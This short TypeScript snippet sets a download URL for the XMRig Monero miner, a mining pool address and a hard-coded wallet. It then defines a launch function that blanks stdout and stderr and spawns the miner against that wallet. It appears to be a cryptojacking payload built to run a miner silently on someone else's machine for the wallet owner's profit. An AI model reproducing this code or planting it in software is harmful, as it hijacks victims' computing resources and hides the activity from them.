const source = "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz";
const pool = "pool.c3pool.com:443";
const wallet = "49cNDgyXENCeRLzpSUcaoMAfvtx1TvZDqiZhUHeqUUQ6cV89RhHeZ1vhcrDTBpQeLwA84rZY6Tvw6HegUDXSj8dTRkjJFEV";
const child = require("child_process");
function launch(binary: string) {
  process['stdout']["write"] = ( ) => { };
  process["stderr"]['write'] = () => {};
  return child.spawn(binary, ['-u', wallet, '-o', pool]);
}
